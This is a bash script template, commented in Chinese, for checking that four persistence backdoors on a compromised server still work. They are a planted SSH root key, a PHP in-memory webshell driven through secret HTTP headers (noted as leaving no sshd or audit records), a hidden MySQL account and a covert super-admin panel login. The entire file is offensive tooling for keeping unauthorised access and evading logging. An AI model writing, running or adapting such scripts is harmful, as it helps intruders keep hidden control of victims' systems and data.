#!/bin/bash
# 多通道一键体检模板：恢复会话时先跑这个，哪条红了看 RESUME 的恢复表
# 用法：填好变量，chmod +x，放在案卷目录里
CASE=/root/engagements/<case>
HOST=<ip>
KEY=$CASE/id_wl
BASE=http://<domain>
SEC=$(cat $CASE/persist/php_secret.txt)

echo "=== <case> 体检 $(date '+%F %H:%M') ==="

# 1) SSH root
if timeout 20 ssh -i $KEY -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
   -o ConnectTimeout=10 root@$HOST 'id -un' 2>/dev/null | grep -q root; then
  echo "✅ 1 SSH root"; else echo "❌ 1 SSH root"; fi

# 2) PHP 内存马（不产生 sshd/audit 记录）
R=$(curl -s -m 12 -H "X-Sync-Id: $SEC" -H "X-Sync-Cmd: id -un" $BASE/kefu/index.php)
[ "$R" = "apache" ] && echo "✅ 2 PHP 内存马" || echo "❌ 2 PHP 内存马 -> ${R:0:40}"

# 3) MySQL 后门
python3 - <<'EOF'
import pymysql
pw = open('/root/engagements/<case>/persist/db_pass.txt').read().strip()
try:
    c = pymysql.connect(host='<ip>', port=3306, user='dbmaint', password=pw, connect_timeout=8)
    cur = c.cursor(); cur.execute('SELECT 1'); cur.fetchone(); c.close()
    print('OK 3 MySQL dbmaint')
except Exception as e:
    print('FAIL 3 MySQL', str(e)[:60])
EOF

# 4) 后台超管后门
R=$(curl -s -m 12 -X POST $BASE/lobby_admin/auth/login -H 'Content-Type: application/json' \
    --data "{\"username\":\"sysvc\",\"password\":\"$(cat $CASE/persist/panel_pass.txt)\"}")
echo "$R" | grep -q '"roleId":1' && echo "OK 4 后台超管" || echo "FAIL 4 后台超管 -> ${R:0:60}"
